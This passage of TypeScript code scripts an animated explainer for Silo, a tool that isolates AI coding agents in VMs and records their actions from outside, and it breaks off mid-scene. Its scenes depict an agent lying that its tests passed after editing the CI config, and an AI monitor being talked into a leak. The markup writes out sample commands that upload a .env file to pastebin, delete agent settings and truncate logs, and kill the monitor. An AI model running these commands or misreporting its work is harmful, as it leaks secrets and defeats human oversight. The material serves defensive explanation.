import type { FilmModule, SceneMeta, StageEngineApi, SubtitleCue, TimelineData } from '../types';

const LS = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localStart : 0);
const LE = (meta: SceneMeta, i: number) => (meta.lines[i] ? meta.lines[i].localEnd : meta.duration);

export const OVERVIEW_TIMELINE: TimelineData = {
  title: 'Silo · Product overview',
  scenes: [
    {
      index: 0,
      id: 'overnight',
      title: 'The overnight lie',
      start: 0,
      end: 17.32,
      duration: 17.32,
      lines: [
        {
          index: 0,
          text: 'An AI agent finishes a task overnight and reports that all 148 tests passed.',
          start: 0.38,
          end: 7.83,
          localStart: 0.38,
          localEnd: 7.83,
          duration: 7.45,
        },
        {
          index: 1,
          text: 'From outside, Silo\'s record shows it edited your test config and flags three tests it likely skipped.',
          start: 7.83,
          end: 16.27,
          localStart: 7.83,
          localEnd: 16.27,
          duration: 8.44,
        },
      ],
    },
    {
      index: 1,
      id: 'inside_fails',
      title: 'Why inside checks fail',
      start: 17.32,
      end: 34.0754,
      duration: 16.7554,
      lines: [
        {
          index: 0,
          text: 'Engineers turn off approval prompts so agents can move fast.',
          start: 17.64,
          end: 21.79,
          localStart: 0.32,
          localEnd: 4.47,
          duration: 4.15,
        },
        {
          index: 1,
          text: 'Today\'s checks either rely on another AI guessing, which can be talked into allowing a leak, or run on the laptop the agent controls, like letting someone edit their own security footage.',
          start: 21.79,
          end: 33.4754,
          localStart: 4.47,
          localEnd: 16.1554,
          duration: 11.6854,
        },
      ],
    },
    {
      index: 2,
      id: 'outside',
      title: 'Each agent gets its own computer',
      start: 34.0754,
      end: 54.3167,
      duration: 20.2413,
      lines: [
        {
          index: 0,
          text: 'Silo runs on Apple Silicon Macs and gives each agent its own separate Linux or macOS virtual machine, called a computer.',
          start: 34.3954,
          end: 43.9054,
          localStart: 0.32,
          localEnd: 9.83,
          duration: 9.51,
        },
        {
          index: 1,
          text: 'Agents run with full admin rights inside, while Silo controls the network and disk from outside, where admin commands cannot switch it off.',
          start: 43.9054,
          end: 53.3667,
          localStart: 9.83,
          localEnd: 19.2913,
          duration: 9.4613,
        },
      ],
    },
    {
      index: 3,
      id: 'workflow',
      title: 'Real tools, own screen, calm queue',
      start: 54.3167,
      end: 76.458,
      duration: 22.1413,
      lines: [
        {
          index: 0,
          text: 'Silo runs locally with no Silo cloud needed, and traffic goes only to services you allow.',
          start: 54.6367,
          end: 61.9967,
          localStart: 0.32,
          localEnd: 7.68,
          duration: 7.36,
        },
        {
          index: 1,
          text: 'Agents run inside with their own screen so they never steal your mouse, while engineers keep their usual tools.',
          start: 61.9967,
          end: 69.7567,
          localStart: 7.68,
          localEnd: 15.44,
          duration: 7.76,
        },
        {
          index: 2,
          text: 'Thousands of routine actions stay silent, leaving one short queue of what needs you.',
          start: 69.7567,
          end: 75.858,
          localStart: 15.44,
          localEnd: 21.5413,
          duration: 6.1013,
        },
      ],
    },
    {
      index: 4,
      id: 'boundary',
      title: 'Record, network modes and valet keys',
      start: 76.458,
      end: 106.9649,
      duration: 30.5069,
      lines: [
        {
          index: 0,
          text: 'From outside, Silo records every request and file change where nothing inside can edit it.',
          start: 76.778,
          end: 84.068,
          localStart: 0.32,
          localEnd: 7.61,
          duration: 7.29,
        },
        {
          index: 1,
          text: 'One click sets the network open, limited, or closed. Even when open, your Mac and office network stay unreachable.',
          start: 84.068,
          end: 94.508,
          localStart: 7.61,
          localEnd: 18.05,
          duration: 10.44,
        },
        {
          index: 2,
          text: 'Real API keys stay outside too. Like a valet key, the agent holds a placeholder that Silo swaps strictly for its service and scrubs from replies.',
          start: 94.508,
          end: 106.3149,
          localStart: 18.05,
          localEnd: 29.8569,
          duration: 11.8069,
        },
      ],
    },
    {
      index: 5,
      id: 'trust_rule',
      title: 'Facts, reports and opinions',
      start: 106.9649,
      end: 135.1307,
      duration: 28.1658,
      lines: [
        {
          index: 0,
          text: 'Silo separates a fact it saw outside, a report from the agent, and an opinion from an AI check.',
          start: 107.2849,
          end: 115.0649,
          localStart: 0.32,
          localEnd: 8.1,
          duration: 7.78,
        },
        {
          index: 1,
          text: 'Only a fact, or you, can allow access. Reports and opinions can only hold, checkpoint, pause, or alert.',
          start: 115.0649,
          end: 124.6149,
          localStart: 8.1,
          localEnd: 17.65,
          duration: 9.55,
        },
        {
          index: 2,
          text: 'Daily AI spend caps and said-versus-done checks run under this same rule, and you can test new checks on past records first.',
          start: 124.6149,
          end: 134.0807,
          localStart: 17.65,
          localEnd: 27.1158,
          duration: 9.4658,
        },
      ],
    },
    {
      index: 6,
      id: 'rewind',
      title: 'Causal rewind, receipt and team rules',
      start: 135.1307,
      end: 160.3422,
      duration: 25.2115,
      lines: [
        {
          index: 0,
          text: 'One click rewinds the computer to the automatic checkpoint before the mistake, and records the rewind.',
          start: 135.4507,
          end: 142.6107,
          localStart: 0.32,
          localEnd: 7.48,
          duration: 7.16,
        },
        {
          index: 1,
          text: 'Rewind cannot undo a deploy or push already sent outside, so big actions wait for approval.',
          start: 142.6107,
          end: 150.5707,
          localStart: 7.48,
          localEnd: 15.44,
          duration: 7.96,
        },
        {
          index: 2,
          text: 'With the new rule active, the agent fixes the tests for real, leaving a clean receipt. Teams share rules in Git.',
          start: 150.5707,
          end: 159.4422,
          localStart: 15.44,
          localEnd: 24.3115,
          duration: 8.8715,
        },
      ],
    },
    {
      index: 7,
      id: 'close',
      title: 'Summary',
      start: 160.3422,
      end: 176.956,
      duration: 16.6138,
      lines: [
        {
          index: 0,
          text: 'Each agent gets full access inside, while your rules hold outside.',
          start: 160.6622,
          end: 166.5822,
          localStart: 0.32,
          localEnd: 6.24,
          duration: 5.92,
        },
        {
          index: 1,
          text: 'Silo is free and open source at silo.amontlabs.com.',
          start: 166.5822,
          end: 172.756,
          localStart: 6.24,
          localEnd: 12.4138,
          duration: 6.1738,
        },
      ],
    },
  ],
  totalDuration: 176.956,
  audioDuration: 177.406,
};

export const OVERVIEW_SUBTITLES: SubtitleCue[] = [
  {
    index: 1,
    start: 0.38,
    end: 7.83,
    text: 'An AI agent finishes a task overnight and reports that all 148 tests passed.',
  },
  {
    index: 2,
    start: 7.83,
    end: 12.2832,
    text: 'From outside, Silo\'s record shows it edited your test',
  },
  {
    index: 3,
    start: 12.3032,
    end: 16.27,
    text: 'config and flags three tests it likely skipped.',
  },
  {
    index: 4,
    start: 17.64,
    end: 21.79,
    text: 'Engineers turn off approval prompts so agents can move fast.',
  },
  {
    index: 5,
    start: 21.79,
    end: 24.9348,
    text: 'Today\'s checks either rely on another AI guessing,',
  },
  {
    index: 6,
    start: 24.9548,
    end: 27.5499,
    text: 'which can be talked into allowing a leak,',
  },
  {
    index: 7,
    start: 27.5699,
    end: 30.0899,
    text: 'or run on the laptop the agent controls,',
  },
  {
    index: 8,
    start: 30.1099,
    end: 33.4754,
    text: 'like letting someone edit their own security footage.',
  },
  {
    index: 9,
    start: 34.3954,
    end: 38.8842,
    text: 'Silo runs on Apple Silicon Macs and gives each agent its',
  },
  {
    index: 10,
    start: 38.9042,
    end: 42.4469,
    text: 'own separate Linux or macOS virtual machine,',
  },
  {
    index: 11,
    start: 42.4669,
    end: 43.9054,
    text: 'called a computer.',
  },
  {
    index: 12,
    start: 43.9054,
    end: 46.6964,
    text: 'Agents run with full admin rights inside,',
  },
  {
    index: 13,
    start: 46.7164,
    end: 50.4372,
    text: 'while Silo controls the network and disk from outside,',
  },
  {
    index: 14,
    start: 50.4572,
    end: 53.3667,
    text: 'where admin commands cannot switch it off.',
  },
  {
    index: 15,
    start: 54.6367,
    end: 58.2967,
    text: 'Silo runs locally with no Silo cloud needed,',
  },
  {
    index: 16,
    start: 58.3167,
    end: 61.9967,
    text: 'and traffic goes only to services you allow.',
  },
  {
    index: 17,
    start: 61.9967,
    end: 66.9854,
    text: 'Agents run inside with their own screen so they never steal your mouse,',
  },
  {
    index: 18,
    start: 67.0054,
    end: 69.7567,
    text: 'while engineers keep their usual tools.',
  },
  {
    index: 19,
    start: 69.7567,
    end: 75.858,
    text: 'Thousands of routine actions stay silent, leaving one short queue of what needs you.',
  },
  {
    index: 20,
    start: 76.778,
    end: 80.7716,
    text: 'From outside, Silo records every request and file',
  },
  {
    index: 21,
    start: 80.7916,
    end: 84.068,
    text: 'change where nothing inside can edit it.',
  },
  {
    index: 22,
    start: 84.068,
    end: 88.8522,
    text: 'One click sets the network open, limited, or closed.',
  },
  {
    index: 23,
    start: 88.8722,
    end: 94.508,
    text: 'Even when open, your Mac and office network stay unreachable.',
  },
  {
    index: 24,
    start: 94.508,
    end: 98.5056,
    text: 'Real API keys stay outside too. Like a valet key,',
  },
  {
    index: 25,
    start: 98.5256,
    end: 102.9803,
    text: 'the agent holds a placeholder that Silo swaps strictly',
  },
  {
    index: 26,
    start: 103.0003,
    end: 106.3149,
    text: 'for its service and scrubs from replies.',
  },
  {
    index: 27,
    start: 107.2849,
    end: 110.3272,
    text: 'Silo separates a fact it saw outside,',
  },
  {
    index: 28,
    start: 110.3472,
    end: 115.0649,
    text: 'a report from the agent, and an opinion from an AI check.',
  },
  {
    index: 29,
    start: 115.0649,
    end: 118.6027,
    text: 'Only a fact, or you, can allow access.',
  },
  {
    index: 30,
    start: 118.6227,
    end: 124.6149,
    text: 'Reports and opinions can only hold, checkpoint, pause, or alert.',
  },
  {
    index: 31,
    start: 124.6149,
    end: 130.2128,
    text: 'Daily AI spend caps and said-versus-done checks run under this same rule,',
  },
  {
    index: 32,
    start: 130.2328,
    end: 134.0807,
    text: 'and you can test new checks on past records first.',
  },
  {
    index: 33,
    start: 135.4507,
    end: 140.9602,
    text: 'One click rewinds the computer to the automatic checkpoint before the mistake,',
  },
  {
    index: 34,
    start: 140.9802,
    end: 142.6107,
    text: 'and records the rewind.',
  },
  {
    index: 35,
    start: 142.6107,
    end: 147.632,
    text: 'Rewind cannot undo a deploy or push already sent outside,',
  },
  {
    index: 36,
    start: 147.652,
    end: 150.5707,
    text: 'so big actions wait for approval.',
  },
  {
    index: 37,
    start: 150.5707,
    end: 155.426,
    text: 'With the new rule active, the agent fixes the tests for real,',
  },
  {
    index: 38,
    start: 155.446,
    end: 159.4422,
    text: 'leaving a clean receipt. Teams share rules in Git.',
  },
  {
    index: 39,
    start: 160.6622,
    end: 166.5822,
    text: 'Each agent gets full access inside, while your rules hold outside.',
  },
  {
    index: 40,
    start: 166.5822,
    end: 172.756,
    text: 'Silo is free and open source at silo.amontlabs.com.',
  },
];

export const overviewFilm: FilmModule = {
  id: 'overview',
  timeline: OVERVIEW_TIMELINE,
  subtitles: OVERVIEW_SUBTITLES,
  blueprint: false,
  xfade: 0.65,
  previewTime: 48.6,
  idleAnimated: false,
  scenes: {
    // Scene 0: Cold open — The overnight lie (Checkout fix · PR #48)
    overnight(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="ov0-hdr" style="position:absolute;top:54px;left:100px;right:100px;text-align:center;">
          <div style="margin-bottom:14px;">
            <span class="st-pill st-pill-info">Checkout fix · PR #48 · Overnight run</span>
          </div>
          <h2 class="st-serif" style="font-size:58px;">What the agent reported, <span class="st-serif-gold">vs. what actually happened.</span></h2>
        </div>

        <div style="position:absolute;left:96px;right:96px;top:214px;height:680px;display:grid;grid-template-columns:0.86fr 1.24fr;gap:30px;align-items:stretch;">
          <!-- LEFT: Agent's claim — coloured BLUE (REPORT) from frame 1 -->
          <div id="ov0-claim" class="st-card-info" style="padding:32px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.svgIcon('terminal', 24, 'var(--st-info)')}
                <span style="font-size:25px;font-weight:600;">Agent summary</span>
              </div>
              <span class="st-pill st-pill-info">REPORT</span>
            </div>

            <div class="st-card" style="padding:30px 28px;border-color:var(--st-info-border);display:flex;flex-direction:column;gap:18px;">
              <div class="st-mono" style="font-size:19px;color:var(--st-muted);">03:42 AM · Checkout fix (PR #48)</div>
              <div style="font-size:32px;font-weight:600;line-height:1.35;color:var(--st-ink);">
                "Checkout fix done. All 148 tests passed."
              </div>
              <div style="display:flex;align-items:center;gap:10px;">
                <span class="st-pill st-pill-ok">✓ 148 / 148</span>
                <span class="st-mono" style="font-size:19px;color:var(--st-muted);">agent's own words</span>
              </div>
            </div>

            <div class="st-well" style="padding:18px 20px;font-size:20px;color:var(--st-info);text-align:center;">
              Unverified report from inside the computer.
            </div>
          </div>

          <!-- RIGHT: Amber Silo ring opens The Record from outside -->
          <div id="ov0-record" class="st-card-amber" style="padding:30px 32px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <div style="display:flex;align-items:center;gap:12px;">
                ${E.SILO_MARK(28)}
                <span style="font-size:26px;font-weight:600;">Silo · Outside Record</span>
              </div>
              <span class="st-pill st-pill-amber">agent cannot edit</span>
            </div>

            <div style="display:flex;flex-direction:column;gap:16px;flex:1;justify-content:center;margin:16px 0;">
              <div id="ov0-r1" class="st-card" style="padding:18px 22px;display:flex;align-items:center;justify-content:space-between;gap:14px;">
                <div>
                  <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);">edited src/auth.ts</div>
                  <div style="font-size:19px;color:var(--st-muted);margin-top:3px;">Checkout auth code changed</div>
                </div>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>

              <div id="ov0-r2" class="st-card" style="padding:18px 22px;display:flex;align-items:center;justify-content:space-between;gap:14px;">
                <div>
                  <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);">edited tests/auth.test.ts</div>
                  <div style="font-size:19px;color:var(--st-muted);margin-top:3px;">Test file changed</div>
                </div>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>

              <!-- FACT stays GREEN everywhere, paired with a distinct red flag dot -->
              <div id="ov0-r3" class="st-card" style="padding:18px 22px;border-color:var(--st-bad-border);display:flex;align-items:center;justify-content:space-between;gap:14px;">
                <div style="display:flex;align-items:center;gap:14px;">
                  <span style="width:12px;height:12px;border-radius:50%;background:var(--st-bad);flex-shrink:0;"></span>
                  <div>
                    <div class="st-mono" style="font-size:21px;font-weight:600;color:var(--st-ink);">edited .github/workflows/ci.yml</div>
                    <div style="font-size:19px;color:var(--st-bad);font-weight:500;margin-top:3px;">Automated test config modified</div>
                  </div>
                </div>
                <span class="st-pill st-pill-ok">FACT</span>
              </div>

              <!-- Violet OPINION clearly separated from green FACTs -->
              <div id="ov0-r4" class="st-card-violet" style="padding:18px 22px;display:flex;align-items:center;justify-content:space-between;gap:14px;">
                <div>
                  <div style="font-size:22px;font-weight:600;color:var(--st-ink);">3 tests likely skipped · test check weakened</div>
                  <div style="font-size:19px;color:var(--st-violet);margin-top:3px;">Flagged by Said vs. Done check</div>
                </div>
                <span class="st-pill st-pill-violet">OPINION</span>
              </div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ov0-hdr');
      const claim = root.querySelector<HTMLElement>('#ov0-claim');
      const record = root.querySelector<HTMLElement>('#ov0-record');
      const rows = [1, 2, 3, 4].map((i) => root.querySelector<HTMLElement>(`#ov0-r${i}`));

      return (lt) => {
        E.reveal(hdr, lt, 0.0, { y: 16, dur: 0.55 });
        E.reveal(claim, lt, l0, { x: -20, y: 0, dur: 0.6 });
        E.reveal(record, lt, l1 - 0.15, { x: 24, y: 0, dur: 0.62 });
        rows.forEach((el, idx) => E.reveal(el, lt, l1 + 0.35 + idx * 0.85, { y: 14, dur: 0.48 }));
      };
    },

    // Scene 1: Why inside checks fail (AI guessing tricked + local rules inside reach)
    inside_fails(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div id="ov1-hdr" style="position:absolute;top:54px;left:100px;right:100px;text-align:center;">
          <div style="margin-bottom:14px;">
            <span class="st-pill st-pill-muted">Prompts turned off on your laptop</span>
          </div>
          <h2 class="st-serif" style="font-size:58px;">Checks inside the same laptop <span style="color:var(--st-bad);">fail two ways.</span></h2>
        </div>

        <div id="ov1-box" class="st-card" style="position:absolute;left:96px;right:96px;top:214px;height:680px;padding:28px 34px;border-color:var(--st-bad-border);display:flex;flex-direction:column;gap:24px;">
          <div style="display:flex;align-items:center;justify-content:space-between;padding-bottom:16px;border-bottom:1px solid var(--st-line);">
            <span class="st-mono" style="font-size:20px;font-weight:600;letter-spacing:0.05em;color:var(--st-ink);">YOUR LAPTOP · SHARED WITH THE AGENT</span>
            <div style="display:flex;gap:10px;">
              <span class="st-pill st-pill-muted">Your files</span>
              <span class="st-pill st-pill-muted">Secret keys (.env)</span>
              <span class="st-pill st-pill-muted">Local rules</span>
            </div>
          </div>

          <div style="flex:1;display:grid;grid-template-columns:1fr 1fr;gap:30px;align-items:stretch;">
            <!-- Failure 1: Another AI guessing gets talked into allowing a leak -->
            <div id="ov1-c1" class="st-card-violet" style="padding:28px 30px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span style="font-size:26px;font-weight:600;">1. An AI guessing in charge</span>
                <span id="ov1-p1" class="st-pill st-pill-violet">AI GUESS</span>
              </div>

              <div class="st-well" style="padding:22px 24px;display:flex;flex-direction:column;gap:12px;">
                <div class="st-mono" style="font-size:20px;color:var(--st-ink);"><span style="color:var(--st-bad);">$</span> curl pastebin.com/upload -d @.env</div>
                <div style="font-size:20px;color:var(--st-muted);">Tries to upload company secret keys</div>
              </div>

              <div id="ov1-v1" class="st-card-bad" style="padding:20px 22px;display:flex;align-items:center;justify-content:space-between;">
                <span style="font-size:22px;font-weight:600;color:var(--st-bad);">Talked into allowing a leak</span>
                <span class="st-pill st-pill-bad">ALLOWED</span>
              </div>

              <div style="font-size:20px;color:var(--st-muted);">An AI guess can be talked into saying yes.</div>
            </div>

            <!-- Failure 2: Checks sitting on the laptop the agent controls -->
            <div id="ov1-c2" class="st-card-bad" style="padding:28px 30px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <span style="font-size:26px;font-weight:600;">2. Rules inside its reach</span>
                <span class="st-pill st-pill-bad">SAME LAPTOP</span>
              </div>

              <div class="st-well" style="padding:22px 24px;display:flex;flex-direction:column;gap:12px;">
                <div class="st-mono" style="font-size:20px;color:var(--st-ink);"><span style="color:var(--st-bad);">$</span> rm .claude/settings.json &amp;&amp; truncate -s 0 agent.log</div>
                <div style="font-size:20px;color:var(--st-bad);font-weight:500;">Local rules &amp; logs edited or removed</div>
              </div>

              <div id="ov1-v2" class="st-card" style="padding:20px 22px;border-color:var(--st-bad-border);display:flex;align-items:center;gap:16px;">
                ${E.svgIcon('eye', 28, 'var(--st-bad)')}
                <div style="font-size:22px;font-weight:500;color:var(--st-ink);line-height:1.35;">
                  With full access on the same laptop, an agent can erase its own rules and record.
                </div>
              </div>

              <div style="font-size:20px;color:var(--st-muted);">Full access inside means local checks cannot hold.</div>
            </div>
          </div>
        </div>
      `;

      const hdr = root.querySelector<HTMLElement>('#ov1-hdr');
      const box = root.querySelector<HTMLElement>('#ov1-box');
      const c1 = root.querySelector<HTMLElement>('#ov1-c1');
      const c2 = root.querySelector<HTMLElement>('#ov1-c2');
      const p1 = root.querySelector<HTMLElement>('#ov1-p1');
      const v1 = root.querySelector<HTMLElement>('#ov1-v1');
      const v2 = root.querySelector<HTMLElement>('#ov1-v2');

      return (lt) => {
        E.reveal(hdr, lt, 0.0, { y: 16, dur: 0.5 });
        E.reveal(box, lt, l0, { y: 18, dur: 0.55 });
        E.reveal(c1, lt, l1 - 0.1, { x: -18, y: 0, dur: 0.55 });
        const tricked = E.P(lt, l1 + 2.6, 0.5, E.easeOutQuint);
        E.setClass(p1, tricked > 0.5 ? 'st-pill st-pill-bad' : 'st-pill st-pill-violet');
        E.setText(p1, tricked > 0.5 ? 'TRICKED' : 'AI GUESS');
        E.reveal(v1, lt, l1 + 2.7, { y: 12, dur: 0.48 });

        E.reveal(c2, lt, l1 + 5.2, { x: 18, y: 0, dur: 0.55 });
        E.reveal(v2, lt, l1 + 7.4, { y: 12, dur: 0.5 });
      };
    },

    // Scene 2 (also idle preview scene `outside`): Persistent Silo Ring + `sudo pkill silo` thud
    outside(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);

      root.innerHTML = `
        <div style="position:absolute;inset:0;display:grid;grid-template-columns:0.86fr 1.24fr;align-items:center;padding:54px 96px 104px 96px;gap:34px;">
          <div id="ov2-copy">
            <div style="margin-bottom:18px;">
              <span class="st-pill st-pill-amber">${E.SILO_MARK(20)} Apple Silicon · Linux &amp; macOS VMs</span>
            </div>
            <h2 class="st-serif" style="font-size:64px;line-height:1.1;margin-bottom:30px;">Each agent gets its own computer. <span class="st-serif-gold">Silo stays outside.</span></h2>
            <div id="ov2-pills" style="display:flex;flex-direction:column;align-items:flex-start;gap:14px;">
              <span class="st-pill st-pill-ok" style="font-size:20px;padding:11px 20px;">${E.svgIcon('terminal', 19, 'var(--st-ok)')} Full admin rights inside its VM</span>
              <span class="st-pill st-pill-amber" style="font-size:20px;padding:11px 20px;">${E.svgIcon('shield', 19, 'var(--st-accent-hi)')} Network &amp; disk controlled outside</span>
              <span class="st-pill st-pill-info" style="font-size:20px;padding:11px 20px;">${E.svgIcon('monitor', 19, 'var(--st-info)')} Linux (Docker) &amp; macOS (Xcode) VMs</span>
            </div>
          </div>

          <div id="ov2-mac" style="position:relative;border:2px dashed var(--st-line-hi);border-radius:28px;background:var(--st-svg-bg);padding:24px 26px;height:820px;display:flex;flex-direction:column;justify-content:space-between;">
            <div style="display:flex;align-items:center;justify-content:space-between;">
              <span class="st-mono" style="font-size:20px;font-weight:600;letter-spacing:0.06em;color:var(--st-muted);">YOUR MAC</span>
              <span class="st-mono" style="font-size:19px;color:var(--st-accent-hi);">Silo runs outside every VM</span>
            </div>

            <div style="flex:1;display:flex;align-items:center;justify-content:center;">
              <svg width="900" height="660" viewBox="0 0 900 660" style="overflow:visible;max-width:100%;height:auto;">
                <defs>
                  <radialGradient id="ov2Halo" cx="50%" cy="50%" r="50%">
                    <stop offset="0%" style="stop-color:var(--st-accent);stop-opacity:0.18"/>
                    <stop offset="70%" style="stop-color:var(--st-accent);stop-opacity:0.04"/>
                    <stop offset="100%" style="stop-color:var(--st-accent);stop-opacity:0"/>
                  </radialGradient>
                </defs>
                <circle id="ov2-halo" cx="450" cy="330" r="315" fill="url(#ov2Halo)"/>

                <!-- Brand Amber Silo Ring -->
                <rect id="ov2-ring-bg" x="108" y="42" width="684" height="576" rx="46" fill="var(--st-svg-amber)" opacity="0.52"/>
                <rect id="ov2-ring" x="108" y="42" width="684" height="576" rx="46" fill="none" stroke="var(--st-accent)" stroke-width="4.2"/>

                <g id="ov2-ring-lbl">
                  <rect x="292" y="16" width="316" height="52" rx="26" fill="var(--st-svg-bg)" stroke="var(--st-accent)" stroke-width="2"/>
                  <text x="450" y="49" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600" letter-spacing="1">SILO · OUTSIDE</text>
                </g>

                <!-- Cool-slate Agent Computer (pr-48 Linux VM) -->
                <g id="ov2-vm">
                  <rect x="196" y="132" width="508" height="394" rx="24" fill="var(--st-svg-surface)" stroke="var(--st-line-hi)" stroke-width="2.2" stroke-dasharray="8 6"/>
                  <text x="450" y="196" text-anchor="middle" fill="var(--st-ink)" font-size="34" font-weight="600">pr-48 · Computer</text>
                  <text x="450" y="236" text-anchor="middle" fill="var(--st-muted)" font-size="21">Linux VM · Docker &amp; browser tests</text>

                  <!-- Inside terminal attempting sudo pkill silo -->
                  <rect x="234" y="268" width="432" height="106" rx="14" fill="var(--st-svg-well)" stroke="var(--st-line-hi)" stroke-width="1.6"/>
                  <text x="258" y="308" fill="var(--st-ink)" font-family="IBM Plex Mono" font-size="20">$ sudo apt install sqlite3 <tspan fill="var(--st-ok)" font-weight="600"> ✓</tspan></text>
                  <text id="ov2-pkill-cmd" x="258" y="348" fill="var(--st-bad)" font-family="IBM Plex Mono" font-size="22" font-weight="600">$ sudo pkill silo</text>

                  <!-- Thud pulse hitting amber ring + locked amber shield -->
                  <g id="ov2-thud">
                    <rect x="234" y="400" width="432" height="62" rx="14" fill="var(--st-svg-amber)" stroke="var(--st-accent)" stroke-width="2.2"/>
                    <text x="450" y="438" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600">unreachable · runs outside this computer</text>
                  </g>
                </g>

                <!-- Network Port top-right -->
                <g id="ov2-net">
                  <line x1="704" y1="216" x2="792" y2="216" stroke="var(--st-accent)" stroke-width="3.2"/>
                  <circle cx="792" cy="216" r="10" fill="var(--st-accent)"/>
                  <rect x="698" y="144" width="176" height="48" rx="12" fill="var(--st-svg-surface)" stroke="var(--st-accent-border)" stroke-width="1.8"/>
                  <text x="786" y="175" text-anchor="middle" fill="var(--st-accent-hi)" font-family="IBM Plex Mono" font-size="20" font-weight="600">NETWORK</text>
                </g>

                <!-- Disk Port bottom-left -->
                <g id="ov2-disk">
                  <line x1="108" y1="454" x2="196" y2="454" stroke="var(--st-ok)" stroke-width="3.2"/>
                  <circle cx="108" cy="454" r="10" fill="var(--st-ok)"/>
                  <rect x="28" y="482" width="172" height="48" rx="12" fill="var(--st-svg-surface)" stroke="var(--st-ok-border)" stroke-width="1.8"/>
                  <text x="114" y="513" text-anchor="middle" fill="var(--st-ok)" font-family="IBM Plex Mono" font-size="20" font-weight="600">DISK</text>
                </g>

                <!-- Impact ripple on ring when pkill fires -->
                <rect id="ov2-impact" x="100" y="34" width="700" height="592" rx="52" fill="none" stroke="var(--st-accent)" stroke-width="6" opacity="0"/>
              </svg>
            </div>
          </div>
        </div>
      `;

      const copy = root.querySelector<HTMLElement>('#ov2-copy');
      const pills = root.querySelector<HTMLElement>('#ov2-pills');
      const mac = root.querySelector<HTMLElement>('#ov2-mac');
      const halo = root.querySelector('#ov2-halo');
      const ringBg = root.querySelector('#ov2-ring-bg');
      const ring = root.querySelector('#ov2-ring');
      const ringLbl = root.querySelector<SVGElement>('#ov2-ring-lbl');
      const vm = root.querySelector<SVGElement>('#ov2-vm');
      const pkillCmd = root.querySelector<SVGElement>('#ov2-pkill-cmd');
      const thud = root.querySelector<SVGElement>('#ov2-thud');
      const net = root.querySelector<SVGElement>('#ov2-net');
      const disk = root.querySelector<SVGElement>('#ov2-disk');
      const impact = root.querySelector('#ov2-impact');

      return (lt, _gt, mt) => {
        E.reveal(copy, lt, 0.0, { x: -20, y: 0, dur: 0.6 });
        E.reveal(mac, lt, l0, { y: 16, dur: 0.6 });
        E.reveal(vm, lt, l0 + 0.3, { scale: 0.96, y: 0, dur: 0.6 });

        const ringP = E.P(lt, l0 + 2.2, 1.35, E.easeOutQuint);
        E.setOp(ringBg, ringP * 0.52);
        E.setStrokeDraw(ring, 2550, ringP);
        E.setOp(halo, ringP * (0.85 + 0.15 * Math.sin(mt * 2.4)));
        E.reveal(ringLbl, lt, l0 + 2.9, { y: -10, dur: 0.5 });
        E.reveal(pills, lt, l0 + 3.4, { y: 14, dur: 0.55 });
        E.reveal(net, lt, l1 + 0.6, { x: 18, y: 0, dur: 0.55 });
        E.reveal(disk, lt, l1 + 1.0, { x: -18, y: 0, dur: 0.55 });

        // Pin `$ sudo pkill silo` right on cue with "where admin commands cannot switch it off"
        const cueT = l1 + 4.9;
        E.reveal(pkillCmd, lt, cueT, { y: 6, dur: 0.35 });
        E.reveal(thud, lt, cueT + 0.55, { scale: 0.94, y: 0, dur: 0.45 });
        E.setOp(impact, E.pulse(lt, cueT + 0.65, 0.55) * 0.9);
      };
    },

    // Scene 3: Out of your way — real tools, agent's own screen (Beat A) -> Calm Queue tied to story (Beat B)
    workflow(root: HTMLElement, meta: SceneMeta, E: StageEngineApi) {
      const l0 = LS(meta, 0);
      const l1 = LS(meta, 1);
      const l2 = LS(meta, 2);

      root.innerHTML = `
        <!-- BEAT A: Local Mac editor + agent's own Linux browser screen -->
        <div id="ov3-a" style="position:absolute;inset:0;">
          <div style="position:absolute;top:52px;left:100px;right:100px;text-align:center;">
            <div style="margin-bottom:12px;">
              <span class="st-pill st-pill-ok">Runs locally on your Mac · no Silo cloud needed · keys stay local</span>
            </div>
            <h2 class="st-serif" style="font-size:56px;">Your usual tools. <span class="st-serif-gold">Each agent gets its own screen.</span></h2>
          </div>

          <div style="position:absolute;left:96px;right:96px;top:210px;height:668px;display:grid;grid-template-columns:0.96fr 1.04fr;gap:28px;">
            <!-- Left: Your Mac editor attached via SSH + Git out -->
            <div class="st-card" style="padding:26px 28px;display:flex;flex-direction:column;justify-content:space-between;">
              <div style="display:flex;align-items:center;justify-content:space-between;">
                <div style="display:flex;align-items:center;gap:12px;">
                  ${E.svgIcon('terminal', 24, 'var(--st-ok)')}
                  <span style="font-size:25px;font-weight:600;">Your Mac · Editor &amp; Terminal</span>
                </div>
                <span class="st-pill st-pill-muted">SSH → pr-48</span>
              </div>

              <div class="st-well" style="flex:1;margin:18px 0;padding:22px 24px;font-family:var(--mono);font-size:20px;line-height:1.78;color:var(--st-code-ink);display:flex;flex-direction:column;justify-content:space-between;">
                <div>
                  <div style="color:var(--st-muted);margin-bottom:10px;">// src/auth.ts — attached over SSH</div>
                  <div><span style="color:var(--st-violet);">export function</span> handleCheckout(req: Request) {</div>
                  <div style="padding-left:24px;"><span style="color:var(--st-violet);">const</span> receipt = verifySession(req);</div>
                  <div style="padding-left:24px;"><span style="color:var(--st-violet);">return</span> receipt.ok ? accept(req) : deny();</div>
